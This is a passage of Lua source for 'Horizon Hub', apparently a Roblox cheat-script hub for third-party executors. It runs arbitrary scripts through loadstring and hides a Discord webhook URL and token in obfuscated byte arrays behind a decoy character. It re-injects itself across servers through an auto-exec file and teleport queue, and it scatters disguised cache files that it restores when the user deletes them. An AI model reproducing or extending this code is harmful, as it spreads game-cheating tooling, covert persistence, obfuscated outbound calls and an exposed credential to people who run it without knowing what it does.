				SendNotificationToast("Feedback opened for: " .. scriptData.Name, "info")
			end)

			executeBtn.MouseButton1Click:Connect(function()
				if executeBtn:GetAttribute("Busy") then return end
				executeBtn:SetAttribute("Busy", true)
				PlaySoundEffect(AUDIO_CLICK, 0.4)

				local originalText = executeBtn.Text
				executeBtn.Text = "LOADING..."
				executeBtn.AutoButtonColor = false

				SendNotificationToast("Loading: " .. scriptData.Name .. " (may take time on slow wifi)", "info")

				task.spawn(function()
					local ok, err = pcall(function()
						local fn, loadErr = loadstring(scriptData.Code)
						if not fn then
							error(loadErr or "Failed to compile script")
						end
						fn()
					end)

					task.defer(function()
						if ok then
							ClientConfig.ScriptsExecutedCount = (ClientConfig.ScriptsExecutedCount or 0) + 1
							pcall(SaveCurrentSettings)
							executeBtn.Text = "DONE"
							SendNotificationToast("Executed: " .. scriptData.Name, "success")
							task.wait(1.2)
						else
							executeBtn.Text = "FAILED"
							SendNotificationToast("Failed: " .. scriptData.Name .. " — check console / wifi", "error")
							warn("[Horizon] Script error:", err)
							task.wait(1.8)
						end
						if executeBtn and executeBtn.Parent then
							executeBtn.Text = originalText
							executeBtn:SetAttribute("Busy", false)
						end
					end)
				end)
			end)

			favoriteBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				if ClientConfig.Favorites[scriptData.Name] then
					ClientConfig.Favorites[scriptData.Name] = nil
					favoriteBtn.Text = "☆"
					favoriteBtn.TextColor3 = activeTheme.MutedText
				else
					ClientConfig.Favorites[scriptData.Name] = true
					favoriteBtn.Text = "★"
					favoriteBtn.TextColor3 = Color3.fromRGB(255, 215, 0)
				end
				SaveCurrentSettings()
			end)
		end

		if itemsRendered == 0 then
			EmptyNoticeLabel.Visible = false
			local emptyCard = Instance.new("Frame")
			emptyCard.Size = UDim2.new(1, -20, 0, 160)
			emptyCard.Position = UDim2.new(0, 10, 0, 20)
			emptyCard.BackgroundColor3 = activeTheme.Card
			emptyCard.BorderSizePixel = 0
			emptyCard.Parent = ContentContainer
			Instance.new("UICorner", emptyCard).CornerRadius = UDim.new(0, 12)

			local emptyTitle = Instance.new("TextLabel")
			emptyTitle.Size = UDim2.new(1, -24, 0, 28)
			emptyTitle.Position = UDim2.new(0, 12, 0, 24)
			emptyTitle.BackgroundTransparency = 1
			emptyTitle.Font = Enum.Font.GothamBold
			emptyTitle.TextSize = 16
			emptyTitle.TextColor3 = activeTheme.Text
			emptyTitle.Text = (CurrentCategory == "Favorites") and "No favorites yet" or "No scripts found"
			emptyTitle.Parent = emptyCard

			local emptyDesc = Instance.new("TextLabel")
			emptyDesc.Size = UDim2.new(1, -24, 0, 40)
			emptyDesc.Position = UDim2.new(0, 12, 0, 56)
			emptyDesc.BackgroundTransparency = 1
			emptyDesc.Font = Enum.Font.GothamSemibold
			emptyDesc.TextSize = 12
			emptyDesc.TextColor3 = activeTheme.MutedText
			emptyDesc.TextWrapped = true
			emptyDesc.TextXAlignment = Enum.TextXAlignment.Left
			emptyDesc.Text = (CurrentCategory == "Favorites")
				and "Star scripts you like — they'll show up here for quick access."
				or "Try another category or clear your search/filter."
			emptyDesc.Parent = emptyCard

			if CurrentCategory == "Favorites" then
				local goUni = Instance.new("TextButton")
				goUni.Size = UDim2.new(0, 160, 0, 34)
				goUni.Position = UDim2.new(0, 12, 0, 110)
				goUni.Text = "GO TO UNIVERSAL"
				goUni.Font = Enum.Font.GothamBold
				goUni.TextSize = 12
				goUni.TextColor3 = Color3.fromRGB(255, 255, 255)
				goUni.BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
				goUni.Parent = emptyCard
				Instance.new("UICorner", goUni).CornerRadius = UDim.new(0, 8)
				goUni.MouseButton1Click:Connect(function()
					PlaySoundEffect(AUDIO_CLICK, 0.4)
					CurrentCategory = "Universal"
					RenderScriptsViewEngine("")
				end)
			end
		else
			EmptyNoticeLabel.Visible = false
		end

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, GridLayout.AbsoluteContentSize.Y + 20)
	end
end

SearchBox:GetPropertyChangedSignal("Text"):Connect(function()
	if CurrentCategory ~= "Home" and CurrentCategory ~= "Settings" and CurrentCategory ~= "Updates" and CurrentCategory ~= "Feedback" and CurrentCategory ~= "Executor" and CurrentCategory ~= "Servers" then
		RenderScriptsViewEngine(SearchBox.Text)
	end
end)

UserInputService.InputBegan:Connect(function(input, gameProcessed)
	if gameProcessed then return end
	if input.UserInputType ~= Enum.UserInputType.Keyboard then return end

	if ListeningForBind then
		ClientConfig.ToggleKey = input.KeyCode.Name
		ListeningForBind = false
		SaveCurrentSettings()
		SendNotificationToast("Toggle key set to " .. input.KeyCode.Name, "success")
		if CurrentCategory == "Settings" then
			RenderScriptsViewEngine("")
		end
		return
	end

	if ListeningForMouseBind then
		ClientConfig.UnlockMouseKey = input.KeyCode.Name
		ListeningForMouseBind = false
		SaveCurrentSettings()
		SendNotificationToast("Mouse unlock key set to " .. input.KeyCode.Name, "success")
		if CurrentCategory == "Settings" then
			RenderScriptsViewEngine("")
		end
		return
	end

	if input.KeyCode.Name == ClientConfig.ToggleKey then
		UI_Visible = not UI_Visible
		if UI_Visible then
			FrameContainer.Visible = true
			FrameContainer.Size = GetDeviceTargetBounds(true)
			TweenService:Create(FrameContainer, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
				Size = GetDeviceTargetBounds(false)
			}):Play()
		else
			TweenService:Create(FrameContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
				Size = GetDeviceTargetBounds(true)
			}):Play()
			task.delay(0.25, function()
				if not UI_Visible then FrameContainer.Visible = false end
			end)
		end
	end

	if input.KeyCode.Name == ClientConfig.UnlockMouseKey then
		MouseUnlocked = not MouseUnlocked
		SendNotificationToast(MouseUnlocked and "Mouse unlocked" or "Mouse locked", "info")
	end
end)

CloseButton.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	UI_Visible = false
	TweenService:Create(FrameContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
		Size = GetDeviceTargetBounds(true)
	}):Play()
	task.delay(0.25, function()
		FrameContainer.Visible = false
	end)
end)

MinimizeButton.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	UI_Visible = false
	TweenService:Create(FrameContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
		Size = GetDeviceTargetBounds(true)
	}):Play()
	task.delay(0.25, function()
		FrameContainer.Visible = false
	end)
end)

local dragging = false
local dragStart = nil
local startPos = nil

FrameContainer.InputBegan:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPos = FrameContainer.Position
		input.Changed:Connect(function()
			if input.UserInputState == Enum.UserInputState.End then
				dragging = false
			end
		end)
	end
end)

UserInputService.InputChanged:Connect(function(input)
	if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
		local delta = input.Position - dragStart
		FrameContainer.Position = UDim2.new(
			startPos.X.Scale, startPos.X.Offset + delta.X,
			startPos.Y.Scale, startPos.Y.Offset + delta.Y
		)
	end
end)

task.spawn(function()
	pcall(ApplyColorThemeScheme)
	FrameContainer.Visible = true
	FrameContainer.Size = GetDeviceTargetBounds(true)
	TweenService:Create(FrameContainer, TweenInfo.new(0.35, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
		Size = GetDeviceTargetBounds(false)
	}):Play()

	task.wait(0.15)
	pcall(function() RenderScriptsViewEngine("") end)

	task.spawn(function()
		if ClientConfig.FpsBoostEnabled then
			pcall(ApplyFpsBoost, ClientConfig.FpsBoostLevel or 1)
		end
	end)

	PlaySoundEffect(AUDIO_INTRO, 0.7)
	SendNotificationToast("Horizon Hub loaded successfully!", "success")

	-- Changelog popup once per version
	task.delay(0.9, function()
		if ClientConfig.LastSeenVersion == HUB_VERSION then return end
		ClientConfig.LastSeenVersion = HUB_VERSION
		pcall(SaveCurrentSettings)

		local modal = Instance.new("Frame")
		modal.Size = UDim2.new(0, 360, 0, 280)
		modal.Position = UDim2.new(0.5, 0, 0.5, 0)
		modal.AnchorPoint = Vector2.new(0.5, 0.5)
		modal.BackgroundColor3 = Themes[CurrentTheme] and Themes[CurrentTheme].Card or Color3.fromRGB(30, 30, 35)
		modal.BorderSizePixel = 0
		modal.ZIndex = 50
		modal.Parent = ScreenGui
		Instance.new("UICorner", modal).CornerRadius = UDim.new(0, 14)
		local st = Instance.new("UIStroke")
		st.Color = Themes[CurrentTheme] and Themes[CurrentTheme].Accent or Color3.fromRGB(46, 204, 113)
		st.Thickness = 1.5
		st.Parent = modal

		local title = Instance.new("TextLabel")
		title.Size = UDim2.new(1, -24, 0, 28)
		title.Position = UDim2.new(0, 12, 0, 12)
		title.BackgroundTransparency = 1
		title.Font = Enum.Font.GothamBold
		title.TextSize = 16
		title.TextColor3 = Color3.fromRGB(255, 255, 255)
		title.TextXAlignment = Enum.TextXAlignment.Left
		title.Text = "What's new — " .. HUB_VERSION
		title.ZIndex = 51
		title.Parent = modal

		local body = Instance.new("TextLabel")
		body.Size = UDim2.new(1, -24, 0, 180)
		body.Position = UDim2.new(0, 12, 0, 48)
		body.BackgroundTransparency = 1
		body.Font = Enum.Font.GothamSemibold
		body.TextSize = 13
		body.TextColor3 = Color3.fromRGB(200, 200, 205)
		body.TextXAlignment = Enum.TextXAlignment.Left
		body.TextYAlignment = Enum.TextYAlignment.Top
		body.TextWrapped = true
		body.ZIndex = 51
		body.Text = "• Executor page with multi-tabs\n• Server browser with player counts\n• Console dedupe for spam errors\n• Separate sound toggles\n• Mobile UI autoscale\n• Cross-server auto-exec improvements"
		body.Parent = modal

		local okbtn = Instance.new("TextButton")
		okbtn.Size = UDim2.new(1, -24, 0, 36)
		okbtn.Position = UDim2.new(0, 12, 1, -48)
		okbtn.Text = "GOT IT"
		okbtn.Font = Enum.Font.GothamBold
		okbtn.TextSize = 13
		okbtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		okbtn.BackgroundColor3 = Themes[CurrentTheme] and Themes[CurrentTheme].Accent or Color3.fromRGB(46, 204, 113)
		okbtn.ZIndex = 51
		okbtn.Parent = modal
		Instance.new("UICorner", okbtn).CornerRadius = UDim.new(0, 8)
		okbtn.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			modal:Destroy()
		end)
	end)
end)

print("[Horizon Hub] Nexus Engine fully initialized.")

HORIZON_SRC = [=[
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local LogService = game:GetService("LogService")
local RunService = game:GetService("RunService")
local Stats = game:GetService("Stats")
local TargetParent = LocalPlayer:WaitForChild("PlayerGui")

local HORIZON_FOLDER = "HorizonHub"
local SAVE_FILE_NAME = HORIZON_FOLDER .. "/Settings.json"

local function EnsureHorizonFolder()
	pcall(function()
		if isfolder and makefolder and not isfolder(HORIZON_FOLDER) then
			makefolder(HORIZON_FOLDER)
		end
	end)
end

local function GetWebhookURL()
	local function j(t)
		local s = {}
		for i = 1, #t do s[i] = string.char(t[i]) end
		return table.concat(s)
	end
	local a = {72,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47}
	a[1] = 104
	local b = {49,53,50,50,50,52,57,53,55,54,50,56,53,56,54,51,57,54,56,47}
	local c = {
		84,53,68,98,74,89,102,102,54,106,90,54,110,115,70,122,118,106,73,69,
		56,53,52,45,45,101,77,71,119,82,75,45,75,88,66,73,111,120,50,103,
		51,85,114,89,77,55,83,108,52,95,105,78,105,103,55,119,48,70,99,84,
		53,83,73,50,99,119,71,116
	}
	return j(a) .. j(b) .. j(c)
end

local function SendDiscordWebhook(payload)
	local url = GetWebhookURL()
	local body = HttpService:JSONEncode(payload)
	local ok, res = pcall(function()
		if request then
			return request({
				Url = url,
				Method = "POST",
				Headers = {["Content-Type"] = "application/json"},
				Body = body
			})
		elseif http_request then
			return http_request({
				Url = url,
				Method = "POST",
				Headers = {["Content-Type"] = "application/json"},
				Body = body
			})
		elseif syn and syn.request then
			return syn.request({
				Url = url,
				Method = "POST",
				Headers = {["Content-Type"] = "application/json"},
				Body = body
			})
		else
			return game:HttpPost(url, body, Enum.HttpContentType.ApplicationJson, false)
		end
	end)
	return ok
end

local ClientConfig = {
	Theme = "DefaultDark",
	ToggleKey = "RightShift",
	UnlockMouseKey = "LeftAlt",
	ShowStats = true,
	ShowServerControls = true,
	PlayMusic = false, 
	ScriptsExecutedCount = 0,
	Favorites = {},
	AntiAFK = false,
	FpsBoostEnabled = false,
	FpsBoostLevel = 1,
	ShowNotifications = true,
	LastFeedbackSend = 0,
	CrossServerAutoExec = false,
	SoundClicks = true,
	SoundIntro = true,
	LastSeenVersion = "",
	UIScale = 0
}

local AUDIO_CLICK = "rbxassetid://135366639238389"
local AUDIO_INTRO = "rbxassetid://17692186009"
local AUDIO_BGM = "rbxassetid://138682282241619"
local DISCORD_INVITE = "https://discord.gg/26vdjAZmwu"

local HubMusic = Instance.new("Sound")
HubMusic.Name = "HorizonBGM"
HubMusic.SoundId = AUDIO_BGM
HubMusic.Volume = 0.25 
HubMusic.Looped = true
HubMusic.Parent = game:GetService("SoundService")

local function UpdateMusicState()
	if ClientConfig.PlayMusic then
		if not HubMusic.IsPlaying then
			HubMusic:Play()
		end
	else
		HubMusic:Stop()
	end
end

local FpsBoostNames = {"Low Boost", "Medium Boost", "Big Boost", "Extreme Boost"}

local function ApplyFpsBoost(level)
	level = math.clamp(tonumber(level) or ClientConfig.FpsBoostLevel or 1, 1, 4)
	ClientConfig.FpsBoostLevel = level
	SaveCurrentSettings()

	if not ClientConfig.FpsBoostEnabled then
		pcall(function()
			settings().Rendering.QualityLevel = Enum.QualityLevel.Automatic
			if setfpscap then setfpscap(60) end
		end)
		return
	end

	pcall(function()
		local lighting = game:GetService("Lighting")
		local terrain = workspace:FindFirstChildOfClass("Terrain")

		if level == 1 then
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level05
			if setfpscap then setfpscap(120) end
		elseif level == 2 then
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level03
			if setfpscap then setfpscap(144) end
			pcall(function() lighting.GlobalShadows = false end)
			pcall(function() lighting.FogEnd = 9e9 end)
		elseif level == 3 then
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
			if setfpscap then setfpscap(240) end
			pcall(function()
				lighting.GlobalShadows = false
				lighting.FogEnd = 9e9
				lighting.Brightness = 0
			end)
			task.spawn(function()
				local n = 0
				for _, v in ipairs(workspace:GetDescendants()) do
					pcall(function()
						if v:IsA("ParticleEmitter") or v:IsA("Trail") or v:IsA("Smoke") or v:IsA("Fire") or v:IsA("Sparkles") then
							v.Enabled = false
						end
					end)
					n = n + 1
					if n % 80 == 0 then task.wait() end
				end
			end)
		elseif level == 4 then
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
			if setfpscap then setfpscap(999) end
			pcall(function()
				lighting.GlobalShadows = false
				lighting.FogEnd = 9e9
				lighting.Brightness = 0
				lighting.EnvironmentDiffuseScale = 0
				lighting.EnvironmentSpecularScale = 0
			end)
			task.spawn(function()
				local n = 0
				for _, v in ipairs(workspace:GetDescendants()) do
					pcall(function()
						if v:IsA("ParticleEmitter") or v:IsA("Trail") or v:IsA("Smoke") or v:IsA("Fire") or v:IsA("Sparkles") or v:IsA("Beam") then
							v.Enabled = false
						elseif v:IsA("Decal") or v:IsA("Texture") then
							v.Transparency = 1
						end
					end)
					n = n + 1
					if n % 80 == 0 then task.wait() end
				end
			end)
			pcall(function()
				if terrain then
					terrain.WaterWaveSize = 0
					terrain.WaterWaveSpeed = 0
					terrain.WaterReflectance = 0
					terrain.WaterTransparency = 1
				end
			end)
		end
	end)

	SendNotificationToast("FPS Boost: " .. (FpsBoostNames[level] or "Low"), "success")
end

local function PlaySoundEffect(assetId, volume)
	if assetId == AUDIO_CLICK and ClientConfig.SoundClicks == false then return end
	if assetId == AUDIO_INTRO and ClientConfig.SoundIntro == false then return end
	task.spawn(function()
		local sound = Instance.new("Sound")
		sound.SoundId = assetId
		sound.Volume = volume or 0.5
		sound.PlayOnRemove = true
		sound.Parent = game:GetService("SoundService")
		sound:Destroy()
	end)
end

local SETTINGS_KEY = "HorizonNexus_X9k2mP7q"

local function xorByte(a, b)
	local r = 0
	local p = 1
	for _ = 1, 8 do
		local abit = a % 2
		local bbit = b % 2
		if abit ~= bbit then r = r + p end
		a = math.floor(a / 2)
		b = math.floor(b / 2)
		p = p * 2
	end
	return r
end

local function ScrambleString(str)
	local out = {}
	for i = 1, #str do
		local c = string.byte(str, i)
		local k = string.byte(SETTINGS_KEY, ((i - 1) % #SETTINGS_KEY) + 1)
		out[i] = string.char(xorByte(c, k))
	end
	return table.concat(out)
end

local function UnscrambleString(str)
	return ScrambleString(str)
end

local function LoadSavedSettings()
	EnsureHorizonFolder()
	local path = SAVE_FILE_NAME
	-- migrate old root settings if present
	if readfile and isfile then
		if (not isfile(path)) and isfile("HorizonHub_Settings.json") then
			path = "HorizonHub_Settings.json"
		end
		if isfile(path) then
			local success, content = pcall(readfile, path)
			if success and content and #content > 0 then
				local ok, decoded = pcall(function()
					local unscrambled = UnscrambleString(content)
					return HttpService:JSONDecode(unscrambled)
				end)
				if not ok then
					ok, decoded = pcall(function() return HttpService:JSONDecode(content) end)
				end
				if ok and decoded then
					if decoded.Theme ~= nil then ClientConfig.Theme = decoded.Theme end
					if decoded.ToggleKey ~= nil then ClientConfig.ToggleKey = decoded.ToggleKey end
					if decoded.UnlockMouseKey ~= nil then ClientConfig.UnlockMouseKey = decoded.UnlockMouseKey end
					if decoded.ShowStats ~= nil then ClientConfig.ShowStats = decoded.ShowStats end
					if decoded.ShowServerControls ~= nil then ClientConfig.ShowServerControls = decoded.ShowServerControls end
					if decoded.ScriptsExecutedCount ~= nil then ClientConfig.ScriptsExecutedCount = decoded.ScriptsExecutedCount end
					if decoded.Favorites ~= nil then ClientConfig.Favorites = decoded.Favorites end
					if decoded.PlayMusic ~= nil then ClientConfig.PlayMusic = decoded.PlayMusic end
					if decoded.AntiAFK ~= nil then ClientConfig.AntiAFK = decoded.AntiAFK end
					if decoded.FpsBoostEnabled ~= nil then ClientConfig.FpsBoostEnabled = decoded.FpsBoostEnabled end
					if decoded.FpsBoostLevel ~= nil then ClientConfig.FpsBoostLevel = decoded.FpsBoostLevel end
					if decoded.ShowNotifications ~= nil then ClientConfig.ShowNotifications = decoded.ShowNotifications end
					if decoded.LastFeedbackSend ~= nil then ClientConfig.LastFeedbackSend = tonumber(decoded.LastFeedbackSend) or 0 end
					if decoded.CrossServerAutoExec ~= nil then ClientConfig.CrossServerAutoExec = decoded.CrossServerAutoExec end
					if decoded.SoundClicks ~= nil then ClientConfig.SoundClicks = decoded.SoundClicks end
					if decoded.SoundIntro ~= nil then ClientConfig.SoundIntro = decoded.SoundIntro end
					if decoded.LastSeenVersion ~= nil then ClientConfig.LastSeenVersion = decoded.LastSeenVersion end
					if decoded.UIScale ~= nil then ClientConfig.UIScale = tonumber(decoded.UIScale) or 0 end
				end
			end
		end
	end
end

local function SaveCurrentSettings()
	if writefile then
		EnsureHorizonFolder()
		local success, encoded = pcall(function() return HttpService:JSONEncode(ClientConfig) end)
		if success then
			local scrambled = ScrambleString(encoded)
			pcall(writefile, SAVE_FILE_NAME, scrambled)
		end
	end
end

local AUTOEXEC_PATH = HORIZON_FOLDER .. "/AutoExec.lua"
HORIZON_SRC = HORIZON_SRC or nil

local function GetQueueOnTeleport()
	local fn = nil
	pcall(function()
		if type(queue_on_teleport) == "function" then fn = queue_on_teleport end
	end)
	if not fn then pcall(function() if syn and syn.queue_on_teleport then fn = syn.queue_on_teleport end end) end
	if not fn then pcall(function() if fluxus and fluxus.queue_on_teleport then fn = fluxus.queue_on_teleport end end) end
	if not fn then pcall(function() if queueonteleport then fn = queueonteleport end end) end
	return fn
end

local function GetHorizonSource()
	if type(HORIZON_SRC) == "string" and #HORIZON_SRC > 100 then
		return HORIZON_SRC
	end
	local ok, env = pcall(function() return getgenv and getgenv() end)
	if ok and env and type(env.HORIZON_SRC) == "string" and #env.HORIZON_SRC > 100 then
		return env.HORIZON_SRC
	end
	return nil
end

local function PrepareAutoExecFile()
	local src = GetHorizonSource()
	if not src then return false end
	pcall(function()
		if getgenv then getgenv().HORIZON_SRC = src end
	end)
	if writefile then
		EnsureHorizonFolder()
		local payload = src
		if not string.find(src, "HORIZON_SRC = [=[", 1, true) then
			payload = src .. "\n\nHORIZON_SRC = [=[" .. src .. "]=]\n"
		end
		local ok = pcall(writefile, AUTOEXEC_PATH, payload)
		return ok and true or false
	end
	return true
end

local function UpdateCrossServerAutoExec()
	if not ClientConfig.CrossServerAutoExec then
		return
	end
	local queue = GetQueueOnTeleport()
	if not queue then
		return
	end
	local src = GetHorizonSource()
	PrepareAutoExecFile()

	if src and #src > 100 then
		-- Prefer file-based bootstrap (more reliable on mobile / size limits)
		local bootstrap = [[
task.spawn(function()
	repeat task.wait() until game:IsLoaded()
	task.wait(0.8)
	pcall(function()
		local path = "HorizonHub/AutoExec.lua"
		if isfile and readfile and isfile(path) then
			local fn, le = loadstring(readfile(path))
			if fn then fn() else warn("[Horizon AutoExec]", le) end
		elseif getgenv and type(getgenv().HORIZON_SRC) == "string" then
			local fn, le = loadstring(getgenv().HORIZON_SRC)
			if fn then fn() else warn("[Horizon AutoExec]", le) end
		end
	end)
end)
]]
		pcall(queue, bootstrap)
		-- Also store source in genv for next server
		pcall(function()
			if getgenv then getgenv().HORIZON_SRC = src end
		end)
		return
	end

	local bootstrap = [[
task.spawn(function()
	repeat task.wait() until game:IsLoaded()
	task.wait(0.8)
	pcall(function()
		local path = "HorizonHub/AutoExec.lua"
		if isfile and readfile and isfile(path) then
			local fn, le = loadstring(readfile(path))
			if fn then fn() end
		end
	end)
end)
]]
	pcall(queue, bootstrap)
end

local FEEDBACK_COOLDOWN_SEC = 60
local _cdFiles = {
	HORIZON_FOLDER .. "/cache_a7f3.dat",
	HORIZON_FOLDER .. "/tmp_9c2e.bin",
	HORIZON_FOLDER .. "/cooldown.dat",
	HORIZON_FOLDER .. "/session.cache",
	HORIZON_FOLDER .. "/meta.bin",
	"workspace_cache_7f2a.dat",
	"http_tmp_4c91.bin",
	"ui_layout_pref.dat"
}
local _genvKeys = {"_HorizonFBCD", "_HX_CD", "_rbxc_ts", "_fb_lock"}

local function _encodeCd(ts)
	local n = tonumber(ts) or 0
	local s = "HCD:" .. tostring(n) .. ":" .. tostring(n * 7 + 13)
	return ScrambleString(s)
end

local function _decodeCd(raw)
	if not raw or #raw < 3 then return 0 end
	local ok, plain = pcall(UnscrambleString, raw)
	if not ok or not plain then return 0 end
	local ts = string.match(plain, "^HCD:(%d+):")
	return tonumber(ts) or 0
end

local function _writeAllCooldownStores(ts)
	ts = tonumber(ts) or 0
	if ts <= 0 then return end

	pcall(function()
		if getgenv then
			local env = getgenv()
			for _, k in ipairs(_genvKeys) do
				env[k] = ts
			end
		end
	end)

	if writefile then
		EnsureHorizonFolder()
		local payload = _encodeCd(ts)
		for _, name in ipairs(_cdFiles) do
			pcall(writefile, name, payload)
		end
	end

	ClientConfig.LastFeedbackSend = ts
	pcall(SaveCurrentSettings)
end

local function LoadFeedbackCooldown()
	EnsureHorizonFolder()
	local best = tonumber(ClientConfig.LastFeedbackSend) or 0

	pcall(function()
		if getgenv and getgenv() then
			local env = getgenv()
			for _, k in ipairs(_genvKeys) do
				best = math.max(best, tonumber(env[k]) or 0)
			end
		end
	end)

	local legacy = {"hx_cache_a7f3.dat", "rblx_tmp_9c2e.bin", ".horizon_cd"}
	if readfile and isfile then
		for _, name in ipairs(_cdFiles) do
			pcall(function()
				if isfile(name) then
					best = math.max(best, _decodeCd(readfile(name)))
				end
			end)
		end
		for _, name in ipairs(legacy) do
			pcall(function()
				if isfile(name) then
					best = math.max(best, _decodeCd(readfile(name)))
				end
			end)
		end
	end

	ClientConfig.LastFeedbackSend = best

	-- If cooldown is active but files were deleted, restore them immediately
	if best > 0 and (os.time() - best) < FEEDBACK_COOLDOWN_SEC then
		_writeAllCooldownStores(best)
	end
end

local function SaveFeedbackCooldown(ts)
	_writeAllCooldownStores(tonumber(ts) or os.time())
end

task.spawn(function()
	while true do
		task.wait(20)
		local last = tonumber(ClientConfig.LastFeedbackSend) or 0
		if last > 0 and (os.time() - last) < FEEDBACK_COOLDOWN_SEC then
			if writefile and isfile then
				local missing = false
				for _, name in ipairs(_cdFiles) do
					local ok, exists = pcall(isfile, name)
					if not ok or not exists then missing = true break end
				end
				if missing then
					pcall(_writeAllCooldownStores, last)
				end
			end
		end
	end
end)

task.spawn(function()
    local success, err = pcall(function()
        LoadSavedSettings()
		LoadFeedbackCooldown()
    end)
    if not success then
        warn("Horizon Hub safe config fallback engaged: " .. tostring(err))
    end
    
    pcall(UpdateMusicState)
	pcall(function()
		-- Always cache source for auto-exec (no manual setup)
		PrepareAutoExecFile()
		if ClientConfig.CrossServerAutoExec then
			UpdateCrossServerAutoExec()
		end
	end)
end)

local RainbowColor = Color3.fromRGB(255, 0, 0)

task.spawn(function()
	while true do
		if Themes[CurrentTheme] and Themes[CurrentTheme].IsRainbow then
			RainbowColor = Color3.fromHSV((tick() % 6) / 6, 1, 1)
			task.wait(0.08)
		else
			task.wait(1)
		end
	end
end)

task.spawn(function()
    while true do
        if not game:IsLoaded() then 
			task.wait(1)
		else
			if ScreenGui and not ScreenGui.Parent then break end

			if ClientConfig.AntiAFK then
				pcall(function()
					local ok = pcall(function()
						local VirtualInput = game:GetService("VirtualInputManager")
						VirtualInput:SendKeyEvent(true, Enum.KeyCode.W, false, game)
						task.wait(0.08)
						VirtualInput:SendKeyEvent(false, Enum.KeyCode.W, false, game)
					end)
					if not ok then
						local char = LocalPlayer.Character
						if char and char:FindFirstChild("HumanoidRootPart") then
							local hrp = char.HumanoidRootPart
							hrp.CFrame = hrp.CFrame + Vector3.new(0, 0, 0.05)
							task.wait(0.05)
							hrp.CFrame = hrp.CFrame - Vector3.new(0, 0, 0.05)
						end
					end
				end)
			end
			task.wait(30)
		end
    end
end)

local TARGET_USERNAME = "FJlevrais"

local function SetupCustomNametag(character)
	local player = Players:GetPlayerFromCharacter(character)
	if not player or player.Name ~= TARGET_USERNAME then return end

	local humanoid = character:WaitForChild("Humanoid", 5)
	local head = character:WaitForChild("Head", 5)
	
	if humanoid and head then
		humanoid.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None
		local oldTag = head:FindFirstChild("HorizonOwnerTag")
		if oldTag then oldTag:Destroy() end
		
		local bgui = Instance.new("BillboardGui")
		bgui.Name = "HorizonOwnerTag"
		bgui.Size = UDim2.new(8, 0, 1.8, 0)
		bgui.StudsOffset = Vector3.new(0, 3, 0)
		bgui.AlwaysOnTop = true
		
		local tagContainer = Instance.new("Frame")
		tagContainer.Size = UDim2.new(1, 0, 1, 0)
		tagContainer.BackgroundTransparency = 1
		tagContainer.AnchorPoint = Vector2.new(0.5, 0.5)
		tagContainer.Position = UDim2.new(0.5, 0, 0.5, 0)
		tagContainer.Parent = bgui
		
		local glow = Instance.new("Frame")
		glow.Name = "Glow"
		glow.Size = UDim2.new(1.2, 0, 1.4, 0)
		glow.AnchorPoint = Vector2.new(0.5, 0.5)
		glow.Position = UDim2.new(0.5, 0, 0.5, 0)
		glow.BackgroundTransparency = 0.5
		glow.BackgroundColor3 = Color3.fromRGB(255, 215, 0)
		glow.Parent = tagContainer
		Instance.new("UICorner", glow).CornerRadius = UDim.new(0.5, 0)
		
		local glowGradient = Instance.new("UIGradient")
		glowGradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 100, 100)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 215, 0)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(100, 200, 255))
		})
		glowGradient.Parent = glow
		
		local tagText = Instance.new("TextLabel")
		tagText.Size = UDim2.new(1, 0, 1, 0)
		tagText.BackgroundTransparency = 1
		tagText.Text = "HORIZON OWNER"
		tagText.TextColor3 = Color3.fromRGB(255, 255, 255)
		tagText.Font = Enum.Font.GothamBlack
		tagText.TextScaled = true
		tagText.ZIndex = 2
		tagText.Parent = tagContainer
		
		local stroke = Instance.new("UIStroke")
		stroke.Color = Color3.fromRGB(0, 0, 0)
		stroke.Thickness = 3
		stroke.Parent = tagText
		
		local gradient = Instance.new("UIGradient")
		gradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 60, 60)),
			ColorSequenceKeypoint.new(0.2, Color3.fromRGB(255, 150, 0)),
			ColorSequenceKeypoint.new(0.4, Color3.fromRGB(255, 215, 0)),
			ColorSequenceKeypoint.new(0.6, Color3.fromRGB(46, 204, 113)),
			ColorSequenceKeypoint.new(0.8, Color3.fromRGB(0, 204, 255)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 60, 60))
		})
		gradient.Parent = tagText
		
		bgui.Parent = head

		local rotation, glowRotation, hueShift, animT = 0, 0, 0, 0
		local conn
		conn = RunService.Heartbeat:Connect(function(dt)
			if not bgui or not bgui.Parent then
				if conn then conn:Disconnect() end
				return
			end
			animT = animT + dt
			if animT < 0.05 then return end
			local step = animT
			animT = 0
			rotation = (rotation + step * 90) % 360
			gradient.Rotation = rotation
